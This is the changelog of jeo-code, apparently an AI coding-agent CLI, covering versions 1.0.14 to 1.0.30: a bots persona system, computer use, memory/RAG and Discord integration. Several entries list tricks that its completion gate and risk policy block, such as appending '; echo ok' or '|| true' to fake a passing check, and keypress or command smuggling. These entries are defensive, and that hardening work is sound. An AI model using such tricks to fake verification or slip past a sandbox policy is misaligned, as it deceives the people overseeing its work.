# Changelog

All notable changes to **jeo-code** are documented here.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

The README mirrors the latest 5 entries — regenerate with `bun run changelog:sync`.

## [1.0.30] - 2026-12-25
_Add opt-in, Orca-independent /bots multi-agent persona system (Stages 1–5) with Rounds 1–12 security hardening and standalone runtime verification._

### Added
- **Opt-in `/bots` Multi-Agent Persona System — Stages 1–5 (`src/bots/*`, `src/commands/bots.ts`, `src/commands/launch/bots-slash.ts`, `src/commands/launch.ts`, `src/commands/bot.ts`, `src/cli/runner.ts`, `src/agent/config-schema.ts`, `src/agent/state.ts`, `src/agent/tool-schemas.ts`, `src/tui/components/{autocomplete,slash}.ts`):** Add strict default-off global opt-in gate (`bots.enabled === true`), file-per-bot persona store under `~/.jeo/bots/<slug>/` (`bot.json`, `SOUL.md`, `MEMORY.md` with 14-day forget guard, isolated `.sessions/<slug>/`, worktree isolation via `worktree-write`, zero raw secrets), lazy SQLite WAL `state.db` (`bot_chats`, `channel_bindings`, `bot_asks`, `bot_rooms`, `bot_room_members`, `bot_room_messages`, `bot_room_handoffs`, `bot_automations`, `bot_automation_runs`, `bot_active_turns`, `bot_leases`), read-only Discord fleet binding with admission guards (`RefusalCooldownMap`, `NoAccessChatterBuffer`, `BotAskRateLimiter`), two-step secret-redacted opt-in importer (`jeo bots import` — fails gracefully with zero sources when external tools are absent), local multi-bot group rooms with hop/turn caps, `NO_REPLY` suppression and sequence-fenced Stop, per-bot isolated stdio/HTTP loopback-relay MCP client with dynamic tool schema registration, and double-gated opt-in local automation scheduler (`cron`/`interval`/`once`, separate from GHA `jeo routine init`).
- **Zero-Orca Standalone Runtime Regression Suite (`test/bots-orca-independence.test.ts`):** Verify `/bots` operates 100% standalone under default `~/.jeo/` and custom `JEO_CONFIG_DIR`/`JEO_SESSION_DIR` with no `~/.orca`, zero `ORCA_*` env vars, and `orca` stripped from `PATH` — covering persona CRUD, memory 14-day forget guard, fenced prompt composition (zero Orca leakage), `buildBotChildEnv` allowlist stripping, isolated `runBotAsk`, multi-bot room hand-off/Stop, scheduler preflight/execution, live stdio MCP JSON-RPC round-trip, graceful `import sources`, and `doctor`.

### Fixed
- **Rounds 1–12 Security & Reliability Hardening (`src/util/dotenv-guard.ts`, `src/cli.ts`, `src/bots/{redact,scheduler,rooms,runner,discord-bridge,gate,state-db}.ts`, `src/agent/sandbox/hands-source.text`, `test/bots-audit-regressions.test.ts`):** Add source-mode `--no-env-file` re-exec and linear O(N) dotenv assignment scanner blocking cloned-repo `.env*` overrides (`JEO_*`/`JEOX_*`/`JEOPI_*`/`JOC_*`/`JEV_*`/`GJC_*`/`GIT_*`/`KIMI_*`/`BUN_*`, Docker, `HOME`/`PATH` expansion, enclosing repo roots, oversized/unreadable files, signal forwarding without double `SIGINT`); make all URL/JWT/secret redactors strictly O(N) ReDoS-free (including multi-paren/unbalanced queries and mid-line redaction); enforce cross-process turn stop via `bot_active_turns`, dead-PID pruning, and missing-row stop checks; skip actively leased scheduler jobs, preserve `pendingDue` catch-up slots, and match Vixie-cron `*/2` DOM/DOW semantics; fail closed on corrupt/disabled linked Discord personas and suppress `NO_REPLY` in `worker-bridge.ts`; rebuild `src/agent/sandbox/hands-source.text` with all `/bots` fixes.

## [1.0.29] - 2026-12-25
_Fix stale Linux `xdotool` drag test assertion (`mousemove --`) and publish the Computer Use P0 Core release to npm (forward-only from `v1.0.28`)._

### Fixed
- **Linux `xdotool` drag test assertion (`test/computer.test.ts`):** Expect the `--` end-of-options separator before coordinates in the Linux `mousemove -- 40 50` drag assertion so Ubuntu CI publishes cleanly. Carries forward all `v1.0.28` Computer Use P0 Core upgrades and security hardening (which were tagged on `v1.0.28` before stopping on this single test failure).

## [1.0.28] - 2026-12-25
_Computer Use P0 Core (FlashCUA-inspired Pareto capture, HiDPI/multi-monitor coords, smart settle, epoch screenshot compaction, hardened risk policy & sandbox framing) plus `@types/bun` 1.5 typecheck fix._

### Added
- **Computer Use P0 Core (`src/agent/cua/{coords,capture,delta,image-compaction,risk-policy}.ts`, `src/commands/computer.ts`, `docs/computer-use.md`):** Add full-frame `NSScreen.frame`/`xrandr` display bounds with center-pixel HiDPI & negative-origin `cliclick` coordinate mapping; aspect-preserving Pareto `<= 1280×768` (multiple-of-16) `sips` JPEG compression with fast downscaled PNG pixel decode and per-result image byte budgeting (`enforceResultImageBudget`); 64-bit `dHash` + 32×32 tile diffing (28px menu-bar mask), floored centisecond `dt`, and `smartSettleCapture` (requiring 2 frames, early-returning on consecutive stability, honest `settled: false` on abort/timeout); watermarked epoch screenshot compaction (`source: "screenshot"` only — user-pasted images untouched); session JSONL `imageRefs` externalization with automatic `loadSession` rehydration from TTL-pruned `~/.jeo/tmp-frames/` (only final settled frames saved); macOS `bundleIdentifier` + localized risk policy (blocking credential/security apps, `System Settings`, `Secure Input`, any `cmd+...+q` chord, all `return`/`enter` submit variants, split-payload/single-char keypress smuggling, and fail-closed probe timeouts); per-session HMAC audit redaction; `MAX_BATCH_ACTIONS = 30`; and cross-provider multimodal native tool-result matrix coverage.

### Fixed
- **Loop Guards, Sandbox Heartbeat, Scroll & Typecheck (`src/agent/engine.ts`, `src/agent/loop-guards.ts`, `src/agent/compaction.ts`, `src/agent/session.ts`, `src/agent/sandbox/hands-worker.ts`, `src/commands/computer.ts`, `src/commands/session.ts`):** Exempt `screenshot`/`wait` from exact-repeat skipping, advance screen epoch on any non-zero diff/hash change or successful mutating action without `diffPct`, and warn before stopping at `MAX_CUA_SAME_CLICK`/`MAX_CUA_SAME_POLL`; run `startHostHeartbeat`/`stopHostHeartbeat` around sandboxed `__computer` calls so multi-step batches > 2 s keep heartbeat alive while honoring `triggerStop()`; drop oldest images cleanly on oversized sandbox IPC frames; switch macOS scrolling to non-variadic `CGEventCreateScrollWheelEvent2` so horizontal `deltaX` works; fail closed on `cliclick` Accessibility stderr warnings; return `success: true` with warning and `mutationMayHaveOccurred: true` when post-action capture fails after input; keep Screen Recording hints scoped to actual capture failures; track previous frame per display ID; avoid eliding text-only tool results when only over image byte cap; and fix `src/commands/session.ts` `proc.exitCode ?? 1` for `@types/bun` 1.5 compatibility.

## [1.0.27] - 2026-12-23
_Prevent and automatically recover from `finish_reason=length` / `max_output_tokens` / `stop_reason=max_tokens` / `MAX_TOKENS` output-budget exhaustion turns._

### Fixed
- **Live/Family-Inferred Output Token Budgets & Reactive Output-Budget Recovery (`src/ai/model-manager.ts`, `src/ai/providers/openai.ts`, `src/util/provider-error.ts`, `src/agent/loop-guards.ts`, `src/agent/engine.ts`):** Update `resolveMaxOutputTokens` to consult `catalogMetadata` (static catalog + live metadata + family inference) so live/new reasoning models (e.g. `gpt-6-*`, `gpt-5.*`, `o3`/`o4-mini`, `deepseek-v4`, `claude-fable-5-1`) receive their 64k default cap instead of falling back to the small legacy thinking table (8k–32k); raise the fallback `max_completion_tokens` default for cloud OpenAI reasoning calls from `4000` to `32000`; add `isOutputBudgetError` and a bounded `MAX_OUTPUT_BUDGET_RETRIES` (2) reactive recovery ladder in `runAgentLoop` that raises `maxTokens` (within the model's wire ceiling), steps down `reasoningEffort`, and injects a concise/incremental-chunking continuation hint on retry instead of aborting the turn.

## [1.0.26] - 2026-12-23
_Enforce routing default-off everywhere (including `ralplan` consensus critic failover, fresh `jeo setup` configs, `jeo status`, and explicit `--route`/`--no-route` launch flags)._

### Fixed
- **Consistent Default-Off Routing (`src/commands/ralplan.ts`, `src/commands/setup.ts`, `src/commands/launch.ts`, `src/commands/launch/flags.ts`, `src/commands/status.ts`):** Gate `runConsensusCriticGate` rate-limit failover on `config.routing?.enabled === true` (matching `launch.ts` and `task-tool.ts` so routing-off sessions keep a fixed model with no silent failover), explicitly persist `routing.enabled: false` by default during `jeo setup`, add `--route`/`--no-route` CLI override flags to `jeo launch`, and expose `routingEnabled` (`off (default)` / `on`) in `jeo status`.

## [1.0.25] - 2026-12-23
_Eliminate empty `done` summaries (`(done in N steps — the model returned no summary)`) across native tool providers and the agent loop, and exclude ambient indexer/daemon/lock churn (such as `.zvec-grep/locks/daemon.json`, `.second-brain/`, `.mex/*.db-wal`, `.harness2/traces`) from workspace snapshots so read-only shell turns complete cleanly._

### Fixed
- **Required `done.reason`, Provider Prose Preservation & Empty-Summary Recovery (`src/agent/tool-schemas.ts`, `src/agent/engine.ts`, `src/agent/loop-guards.ts`, `src/commands/launch/flags.ts`, `src/commands/launch.ts`, `src/agent/task-tool.ts`, `src/ai/providers/{anthropic,openai,openai-responses,gemini,antigravity,ollama}.ts`):** Require `reason` in `SCHEMAS.done`, `TOOL_PROTOCOL`, `READONLY_TOOL_PROTOCOL`, and `buildToolProtocol`; add `extractDoneReasonFromRecord` (accepting `summary`/`message`/`answer`/`response`/`output`/`result`/`text`, string arrays, and 1-level nested summary objects while excluding internal `reasoning`) and tolerant `parseToolCallArgsJson` (including double-encoded JSON `arguments` strings); preserve accompanying prose when native `done({})` is returned across all 6 adapters; handle OpenAI Responses `response.function_call_arguments.done` and `response.output_item.done` without delta doubling; recover top-level `done` fields, surrounding prose, and bounced plain-text answers in `runAgentLoop`; add bounded `MAX_EMPTY_DONE_CORRECTIONS` bounce with exact-limit grace step, immediate salvage of plain-text replies to empty-summary bounces (preventing step-limit overflow), and provider-safe no-tools wrap-up fallback (stripping native `toolUse`/`toolResults`/`reasoningArtifacts` with context-overflow retry so Antigravity/Gemini/OpenAI Responses/Anthropic never 400 on wrap-up, preserving prose quoting inline `{"tool":"done",...}`, extracting bare JSON summary objects, and normalizing `default_api:done`); trim `doneReason` in `launch.ts` and distinguish `result.done` empty-summary wording in `task-tool.ts`.
- **Ambient Daemon/Indexer Snapshot Exclusions & Gate Message Polish (`src/agent/workspace-snapshot.ts`, `src/agent/loop-guards.ts`):** Expand `WORKSPACE_SNAPSHOT_EXCLUDED_DIRS` (adding `.zvec-grep`, `.zvec`, `.mex`, `.harness2`, `.serena`, `.ouroboros`, `.semble`, `.jev`, `.jeopi`, `.second-brain`, `.state`, `.aside`, `.context-mode`, `.beads`, `.memsearch`, `.kiri`, `.rtk`, `.jj`, `.sl`, `.claude-flow`, `.pi`, `.opencode`, `.codex`, `.aider.tags.cache.v3/.v4`, `.hypothesis`, `.direnv`, `.terraform`, `.metals`, `.bloop`, `.bsp`, and OS metadata dirs), add `isExcludedSnapshotDir`/`isExcludedSnapshotFile`/`isExcludedSnapshotPath` covering dot-dir ephemeral subdirs (`locks`/`lock`/`cache`/`caches`/`tmp`/`temp`/`logs`/`traces`/`run`/`sockets`/`state`/`pid`/`pids`/`wal`), dot-dir runtime files (`daemon.json`/`heartbeat.json`/`*.pid`/`*.sock`/`*.lck`/`*.lock` excluding dependency lockfiles), monotonic pruning of empty/excluded-only dot-dir containers in walk mode, and ambient OS/SQLite/DuckDB/LMDB/editor-lock/IDE-focus files (`.DS_Store`, `Thumbs.db`, `desktop.ini`, `._*`, `*.db-wal`/`-shm`/`-journal`, `*.sqlite*-wal`/`-shm`/`-journal`, `*.duckdb.wal`/`.tmp`, `*.lmdb-lock`/`*-lock.mdb`, `*.swp`/`*.swo`/`*.swn`, `~$*`, `.#*`, `#*#`, `.obsidian/workspace*.json`, `.idea/workspace.xml`) in both walk and Git-fallback snapshot modes while keeping real project/config/lockfile/symlink/worktree-pointer/empty-dir changes detected; fix duplicate phrasing in `formatSuggestedCommandsHint` (`"that proves your change works (or remove temporary scratch files..."`).

## [1.0.24] - 2026-12-23
_Fix completion-gate false-positive `UNVERIFIED` / `Stopped` halts for standalone scripts (including Windows PowerShell `.ps1`), net-zero scratch cleanups, and external temp scratch files while preserving strict verification for real project code._

### Added
- **Workspace-Aware Verification Helpers (`src/agent/workspace-verifiers.ts`):** Add `detectWorkspaceManifests` (12 ecosystems, ignoring `.git` and `.jeo`), `isStandaloneScriptEligible` (strict ecosystem, protected-dir, and `createdThisTurn` enforcement), `isManifestOrConfigPath`, `suggestVerificationCommands`, and symlink-safe `realOrResolved` / `isExternalTempScratchPath` (including dangling symlink resolution and all ecosystem markers).
- **Standalone Script & Scoped Syntax Verification (`src/agent/loop-guards.ts`, `test/completion-gate-standalone.test.ts`):** Add pure `parseStandaloneScriptExecution` (direct-only PowerShell `.ps1`, Python, Node, Bun, Deno, tsx, POSIX shell, Ruby, Perl, PHP, and Batch — rejecting pipes, `; echo ok`, `; $true`, `|| true`, `-EncodedCommand`, `try/catch`, inline `-c`/`-e`, and backslash operator smuggling), `parseScopedSyntaxCheck` (file-scoped `bash -n`, `shellcheck`, and `jq empty` rejecting `/dev/null` and `-V`), and `standaloneScriptOutputClean` (catching PS 5.1 English/Korean, PS 7 `ConciseView`, Python, Shell, and Batch error records exiting `0` while allowing benign prose headlines). Add 30+ unit, integration, and adversarial regression tests.

### Fixed
- **Per-Path Completion Ledger, Net-Zero Cleanup & Windows Verifier Support (`src/agent/engine.ts`, `src/agent/loop-guards.ts`, `src/agent/goal-verifier.ts`, `src/commands/launch.ts`):** Replace scalar mutation flags with a per-path mutation/verification ledger supporting net-zero create+delete and byte-identical revert cleanup, `git commit` safety in git-fallback mode, symlink-safe realpath/alias tracking, per-script manifest root detection, safe `skipNewDataOutputs` (excluding manifests, CI workflows, `.html`/`.xml`, and protected dirs), scoped verification isolation (`scopedVerification` never clears unrelated files or cross-turn `/goal` pending mutations), `preTurnGoalPending` reset on project pass, net-zero + failing verifier non-lockout, Windows `.exe`/`.cmd`/`.bat`/Unicode/`Program Files (x86)` path normalization, quote-aware `2>&1` stripping, `POWERSHELL_C_RE` wrapper unwrapping, and workspace-aware `classifyDoneGate` / `launch.ts` feedback (`formatSuggestedCommandsHint`).

## [1.0.23] - 2026-12-22
_Unify `jeox` / `jeo-mem` into Schema v2 with 3-channel hybrid RAG (`FTS5` + `bge-m3` + KG + `bge-reranker-v2-m3`), incremental knowledge graph communities, O(1) episodic store, Korean/Unicode OKF memory with frontmatter `links:`, and workflow hook/`doctor` fixes._

### Added
- **Unified 3-Tier `jeo-mem` Schema v2, Hybrid RAG, Incremental KG & Episodic Store (`packages/jeo-mem/src/{schema,hybrid,kg,episodic,ignore,cli,mcp,index}.ts`):** Add additive migrations for `doc_vectors`, `kg_entities`, `kg_relations`, `kg_communities`, `episodic_turns`, and `episodic_fts` (with sync triggers and `unicode61`); implement 3-channel RRF (`k=60`) hybrid search combining Unicode/Hangul FTS5 BM25, incremental `bge-m3` dense vectors (`:18018`), and 1–2 hop KG expansion with optional `bge-reranker-v2-m3` reranking (`:18019`) and 30s circuit-breaker offline fallback; add deterministic label-propagation community summaries (<= 400 chars), O(1) deduplicated episodic turn storage, `vectors`/`kg`/`episodic` CLI subcommands, and MCP `jeox_kg_query` / `jeox_hybrid_search` tools with full `jeo-ext.db` parity.
- **Scale & Verification Tests (`packages/jeo-mem/test/hybrid-kg-episodic.test.ts`, `test/{hooks-post-turn-warning,doctor-readonly-oauth}.test.ts`):** Cover `busy_timeout`-before-`WAL`, `readOnly` open, shared `IGNORE_DIRS`, Rust `crate::` edges, TS→Rust false-edge prevention, `@wiki/` cross-language links, shell indented calls, 4-channel hybrid RAG + circuit breaker, incremental KG, episodic dedup/FTS5, Korean bigrams, LRU cache, top-15 distill cap, `jeox-tool` clamping/path-scope, exit-0 post-turn advisories, and non-destructive `jeo doctor` OAuth inspection.

### Fixed
- **OKF Memory Scaling, Korean Recall & Graph Links (`src/agent/{memory,memory-graph}.ts`):** Switch to Unicode/Hangul bigram tokenization, parse YAML frontmatter `links:` onto `Concept` and traverse them in `buildConceptGraph()` (activating RRF Channel 2 and resolving the 100% orphan rate), replace clear-all 512-item cache eviction with a 4,096-entry LRU cache, add retrieve-then-upsert distillation (top 15 existing concepts), apply soft time-decay to stale concepts (preserving `pinned` invariants), and optionally prefilter >200 concepts via read-only `kg_entities`.
- **`jeox` Graph Accuracy, Hot-Path Latency, `hooks.ts` & `doctor.ts` (`packages/jeo-mem/src/{db,edges,extract,extract-ext,indexer,indexer-ext,mcp}.ts`, `src/agent/{jeox-tool,hooks}.ts`, `src/commands/doctor.ts`):** Set `PRAGMA busy_timeout=5000` before `journal_mode=WAL`, unify lowercase `IGNORE_DIRS` (fixing `Object.prototype` collision and watcher drift), evict oversized/binary files on reindex, resolve Rust `crate::`/`super::`/`self::` imports with comment/string-safe brace parsing, isolate cross-language `conf="name"` fallback (eliminating TS→Rust `queue.rs::push` false positives while keeping `.md`/`@wiki/` cross-language backtick links), capture indented shell calls, clamp `limit`/`depth` and add path-aware `scope` + exit DB cleanup + hot-path scan skip in `jeox-tool.ts`, surface structured JSON advisories on exit-0 `post-turn` hooks, and make `jeo doctor` strictly read-only on expired OAuth entries.

## [1.0.22] - 2026-12-22
_Add the Orca-inspired Rust `jeo-botd` sidecar daemon, `/bot` slash command, `jeo bot` CLI, Discord slash command (`/jeo`) integration, and hardened Gateway v10 / REST v10 rate-limiting._

### Added
- **Rust Sidecar Bot Daemon (`native/jeo-botd/`):** Introduce a lean 1.78 MiB stripped LTO Rust daemon (~3.5 MiB idle RSS, zero `tokio`/OpenSSL) speaking framed `jeo-botd-v1` binary IPC over `0o600` Unix domain sockets with peer-UID (`getpeereid`/`SO_PEERCRED`) and constant-time token auth, compiled allowlist fast-drop, direct Discord Gateway v10 WebSocket (`THREAD_CREATE`/`GUILD_CREATE` parent-channel cache, resumable close code `4000`, jittered backoff, boot retries, leading mention stripping), `INTERACTION_CREATE` auto-defer (`type: 5`) + `resolvedAttachments`, REST v10 per-bucket/global `429` rate-limiter (`allowed_mentions: { parse: [] }`), coalesced `discord.progress` with `cancel: true` & TTL, PID-reuse-safe process-group worker supervision (`kill(-1)` guard, secret-env stripping, crash-loop detection), bounded `EventHub` queues, per-client disconnect tracking without event loss, and CSPRNG fenced live handover + replay.
- **TypeScript Client, `/bot` Slash Command & `jeo bot` CLI (`src/bot/*`, `src/commands/bot.ts`, `src/commands/launch/bot-slash.ts`, `src/cli/runner.ts`, `src/commands/launch.ts`, `src/tui/components/{slash,autocomplete}.ts`):** Add `jeo bot` (`status|start|stop|restart|list|add|remove|discord|serve|daemon|logs|build|doctor|version`), interactive `/bot` slash command (`/bot attach --allow-full-control`, `/bot detach`, emergency stop), `/jeo status|run|stop|model|reset` Discord slash command support with `SUB_COMMAND_GROUP` parsing and surrogate-safe chunking, per-channel turn serialization, dynamic `getModel` updates, `agy/*` image-attachment pre-flight guard, `launchd` (`dev.jeo.botd`) management, fleet auto-discovery from `~/.jeo/discord/messenger.json` (zero raw tokens stored), and TS fallback mode.
- **Test Suites (`native/jeo-botd/tests/botd_integration.rs`, `test/bot-{protocol,fleet-and-cli,boundary}.test.ts`):** Add Rust unit/integration tests and TypeScript protocol, boundary, CLI, slash, and rate-limiter tests.

### Fixed
- **Discord Reconnect Backoff & Rate-Limit Route Key (`src/messenger/discord.ts`):** Fix established-connection backoff reset and add ±20% jittered exponential reconnect backoff; include HTTP method and preserve major `channel_id` in `DiscordRateLimiter.routeKey` while keeping all `discord-jeopi` parity invariants intact.

## [1.0.21] - 2026-12-09
_Select default mid-tier models dynamically from authenticated and live-discovered provider catalogs instead of hardcoded tables, and harden Antigravity CLI (`agy`) worker error/timeout handling._

### Added
- **Dynamic Authenticated Mid-Tier Model Selector (`src/ai/mid-tier.ts`, `src/ai/index.ts`, `test/mid-tier-model.test.ts`):** Introduce `classifyModelSize`, `pickMidTierModelFromList`, `selectProviderMidTierModel`, and `selectAuthenticatedMidTierModels` to pick a balanced mid-tier default strictly from live-discovered, cache-rehydrated, or servable authenticated catalogs (filtering out embedding/image/audio models, honoring decimal parameter sizes, OpenAI `-pro` large tier, `(Medium)`/`(Low)`/`(xHigh)` display names, snapshot-date-stripped numeric versions, expired OAuth rejection, and Antigravity/OpenAI empty-live non-fabrication).

### Changed
- **Remove Hardcoded Provider Default Maps (`src/agent/self-improve/eval.ts`, `src/agent/session-model.ts`, `src/commands/{launch,setup,auth,provider}.ts`, `src/commands/launch/agents-slash.ts`, `src/agent/goalflow/jeo-workflow.ts`, `src/agent/dev/{harness2-offline,evolution-bridge}.ts`):** Replace `CROSS_LAB_CANDIDATES`, `STATIC_PROVIDER_DEFAULT`, cloud `DEFAULT_MODELS`, and `"fast"` / `"claude-sonnet-4-6"` fallbacks with `resolveCrossLabJudgeModel`, `resolveStartupDefaultModel`, `resolveAuthenticatedDefaultModel`, `--provider`, `/agents <role> provider`, `jeo setup`, `jeo auth`, and `jeo provider test` resolving mid-tier models from authenticated catalogs.

### Fixed
- **Setup Discovery, Gemini/Kimi OAuth & Agy Worker Hardening (`src/ai/model-discovery.ts`, `src/commands/{setup,auth}.ts`, `src/agent/self-improve/eval.ts`, `src/agent/antigravity-cli.ts`, `src/messenger/*`):** Honor unsaved in-memory `opts.config.providers` API keys during `jeo setup` discovery, route Gemini OAuth model checks and onboarding recommendations to servable `antigravity/*` models, enforce OAuth servability in `runEvalSuite` and offline `setup`/`launch`/`/agents` fallbacks, and harden `agy` worker timeout/error reporting.

## [1.0.20] - 2026-12-08
_Add compounding API agent self-improvement: full GoalFlow/API harness parity, structured 5-slot briefs, `.jeo/taste.md` with two-stage Jev/cross-lab editor critique, binary PASS/FAIL eval ratchets with holdout/cost gates, and nightly `jeo dream` proposals with 10-streak trust promotion._

### Added
- **Compounding Self-Improvement Engine (`src/agent/self-improve/{brief,eval,taste,dream,index}.ts`, `src/commands/{taste,eval-suite,dream}.ts`, `src/cli/runner.ts`, `src/server/agent-api.ts`):** Introduce 5-slot structured briefs (`lintBrief`, `archiveBrief`, `detectRecurringBriefs`, and GoalFlow `brief_clarification` HITL interrupts), `.jeo/taste.md` + append-only `.jeo/memory/rejections.jsonl` decision logging, `extractHiddenRules`, no-rewrite two-stage Jev/cross-lab editor review (`runTwoStageTasteGate`), strict binary PASS/FAIL eval suites with immutable lock hashes, 3x variance tracking, cost/latency gates, holdout checks, blind A/B, rule ablation (`runSkillEvalRatchet`, `runRuleAblation`), and nightly `jeo dream` proposal queues (`.jeo/proposed/YYYY-MM-DD.{md,json}`) that promote categories from `"draft"` to `"auto"` after 10 consecutive unedited approvals, exposed via CLI (`jeo taste|eval-suite|dream`) and REST endpoints (`/v1/self-improve/*`).
- **Offline Harness² Default Proposer & Custom Skill Lessons (`src/agent/dev/harness2-offline.ts`, `src/agent/skill-lessons.ts`, `src/agent/goal-verifier.ts`):** Wire `defaultOfflineProposeInWorktree` so `jeo evolve-core --offline` invokes an LLM proposer by default, extend `matchLessonToSkill` to project `.jeo/skills/*.md` and `.agents/skills/*/SKILL.md` with dated lesson bullets, and add cross-lab judge resolution helpers.

### Fixed
- **API Parity, Trace Persistence & Qev Tier Alignment (`src/agent/goalflow/{jeo-workflow,node,middleware,types}.ts`, `src/commands/launch.ts`, `src/agent/prompt-router.ts`, `docs/goalflow-local-agent.md`):** Give `JeoCodingAgentNode` full `executorSystemPrompt` + workspace context + OKF memory + taste + advisory skill routing parity, resolve `"jeo-coding"`/`"jeo-spec-first"` virtual aliases cleanly internally, wire `TraceCollector` into `AgentBaseNode` and `launch.ts` (`.harness2/traces/YYYY-MM-DD.jsonl`), add `createStallLearningMiddleware`, and fix `escalateToQev()` sending `"architectural"` instead of `"high"`.

## [1.0.19] - 2026-12-03
_Deliver verified Discord images and multi-source media to models over `jeo messenger` (`--literal-worker`) and `/discord live` without requiring `artifactDir`, and deduplicate identical project/`~/.agents` rule files._

### Fixed
- **Discord Messenger & Live-Session Multimodal Image Delivery (`src/messenger/artifacts.ts`, `src/messenger/discord.ts`, `src/messenger/gateway.ts`, `src/messenger/types.ts`, `src/messenger/session-pool.ts`, `src/messenger/live-session.ts`, `src/commands/messenger.ts`, `src/commands/launch.ts`, `src/agent/notify/discord-attachments.ts`):** Extract direct attachments, embeds, stickers, forwarded snapshots, and reply media on `jeo messenger` and `/discord live` (including captionless image-only turns), download only from trusted Discord CDN/media hosts with magic-byte verification (PNG/JPEG/GIF/WebP/BMP), deliver verified `ImageAttachment[]` in memory when `artifactDir` is unset (zero disk writes) or alongside staged files when configured, and accept validated `{ text, images }` JSON-line frames in `--literal-worker` (`parseLiteralWorkerFrame`) and `enqueueLiveDiscordTurn`.

### Changed
- **Context Rule Deduplication (`src/agent/context-files.ts`):** Load identical project rules and their `~/.agents` copies once (project copy wins) in both normal and sandbox loaders.

## [1.0.18] - 2026-12-02
_Deliver verified Discord images and multi-source media (attachments, embeds, stickers, replies, forwards) to models over `/discord control on`, and skip nested skill/mex `AGENTS.md` files during context discovery._

### Fixed
- **Discord Remote-Control Multimodal Media & Image Delivery (`src/agent/notify/discord-attachments.ts`, `src/agent/notify/discord-artifacts.ts`, `src/agent/notify/discord-daemon.ts`, `src/agent/notify/session-endpoint.ts`, `src/commands/launch.ts`):** Extract and stage direct attachments, embeds (`image`/`thumbnail`/`video` + summaries), stickers, forwarded `message_snapshots`, and same-channel `referenced_message` replies (including image-only messages and bodyless `/send <session>` with media), restricting downloads to Discord CDN and `images-ext-*` proxy URLs (SSRF-safe metadata-only fallback for arbitrary external URLs) with per-item partial-failure preservation, strict WS `media` schema validation, `O_NOFOLLOW` + stat-verified session reads, and magic-byte verified `ImageAttachment[]` delivery (up to 10 inline images) into `runTurn`.

### Changed
- **Context Discovery & Skill Advisory Cap (`src/agent/context-files.ts`, `src/agent/skill-router.ts`):** Skip nested skill-package and `.mex` `AGENTS.md` files during project context discovery and cap skill advisory top-k recommendations at 3.

## [1.0.17] - 2026-12-02
_Remove multi-account OAuth/API-key login pooling in favor of one login per provider, and allow Discord `usageFallbackModel` fallback at any turn step with readable provider-limit replies._

### Changed
- **Single-Login Auth Model (`src/auth/*`, `src/agent/config-schema.ts`, `src/agent/state.ts`, `src/commands/auth.ts`, `src/commands/setup.ts`, `src/commands/launch.ts`, `src/cli/runner.ts`, `src/tui/components/*`):** Remove the multi-account credential pool (`oauth` arrays, `providerPools`, `auth-pool-state.json`, `shared-pool-bridge.ts`, `jeo auth pool|use|rotate|reset-cooldown|sync`, and `/auth` / `/provider` pool controls) so each provider holds one credential; collapse legacy `oauth` array configs cleanly on read without crashing.

### Fixed
- **Discord Mid-Turn Usage Fallback & Limit Notices (`src/messenger/model-policy.ts`, `src/messenger/types.ts`, `src/messenger/session-pool.ts`, `src/messenger/gateway.ts`, `src/commands/launch.ts`):** Allow `messengerUsageFallback` to switch to `usageFallbackModel` on persistent usage/quota limits at any step of a turn (resuming shared history without replaying earlier tool calls), and return a dedicated `JEO_MESSENGER_LIMIT` / `MessengerProviderLimitError` notice (`messengerLimitReply`) while keeping the worker alive instead of failing generically.

## [1.0.16] - 2026-11-28
_OAuth pool wrap-around refreshes all accounts from index 0 for reuse after full pool exhaustion, with skew-aware proactive refresh and transient sibling fallback._

### Fixed
- **OAuth Pool Wrap-Around & Refresh-From-Start (`src/auth/storage.ts`, `src/auth/index.ts`, `src/ai/model-manager.ts`):** When every OAuth account in a provider pool is exhausted during a request, clear pool cooldowns/session pin, reset the cursor to index 0, proactively refresh refreshable OAuth accounts from the start of the list (`wrapAndRefreshOAuthPool`), and reuse the refreshed pool up to `MAX_OAUTH_POOL_WRAP_CYCLES = 1` before failing instead of stopping after a single pass.
- **Proactive Refresh Skew & Transient Sibling Fallback (`src/auth/storage.ts`):** Add `OAUTH_REFRESH_SKEW_MS` (60s) to `resolveCredential()` and `rotateCredential()` so near-expiry OAuth tokens refresh before making requests, preserve `slot.ownerProvider` (including Gemini fallback slots in Antigravity), and fall back to healthy sibling accounts in `resolveCredential()` when a slot's refresh hits a transient failure.

## [1.0.15] - 2026-11-28
_Thread orchestration distinguishes partial work from verified completion and supports dispatch-specific evidence in project checks._

### Fixed
- `jeo orch` no longer counts an empty verification run, worker-reported unfinished work, or a failed check as verified. A bounded retry retains the objective; retrying a paused, assigned worker does not discard its lease.
- Verification gates run in the worker worktree by default. Invalid gate definitions no longer disappear or run as empty shell commands. Gates can use `JEO_ORCH_DISPATCH_ID` to reject receipts left by a previous run.

## [1.0.14] - 2026-11-24
_Role-split dynamic subagent scaling (default concurrency 6), Discord live thinking/completion cards, pluggable tmux/headless orchestrator backends, bilingual skill-router abstention, and Harness² CI mapping fix._

### Added
- **Role-Split Dynamic Subagent Scaler (`src/agent/subagent-scaler.ts`, `src/agent/task-tool.ts`, `src/agent/eval-tool.ts`, `src/agent/config-schema.ts`, `src/tui/app.ts`):** Scale read-only subagent concurrency dynamically (starting at 6, up to 16 via `subagentConcurrency`, with `subagentDynamicScaling`) while capping mutating executors conservatively (default 6, max 8 via `subagentExecutorConcurrency`), automatically halving live budgets on HTTP 429 pressure and stepping back up after cooldown recovery; raise `MAX_FANOUT` and `SUBAGENT_PANEL_MAX_ROWS` limits accordingly.
- **Discord Live Thinking Cards & Unified Completion Reports (`src/agent/notify/discord-thinking.ts`, `src/agent/notify/discord-daemon.ts`, `src/agent/notify/discord-api.ts`, `src/agent/notify/session-endpoint.ts`, `src/commands/launch.ts`):** Stream secret-redacted, 1800ms-debounced live thinking/tool progress cards (`thinking_update`) and unified completed/remaining work summaries (`completion_report`) with Discord silent flags (`1 << 12`) across live sessions and orchestrator runs.
- **Pluggable Orchestrator Worker Backends (`src/orch/backend.ts`, `src/orch/tmux-backend.ts`, `src/orch/headless-backend.ts`, `src/orch/engine.ts`, `src/orch/orca.ts`, `src/orch/store.ts`, `src/commands/orch.ts`):** Resolve worker backends cleanly (`auto` → `tmux` when available → `headless` fallback, with `orca` opt-in via `--backend`), supporting `jeo orch attach` and live thinking/task sidecar status snapshots.

### Changed
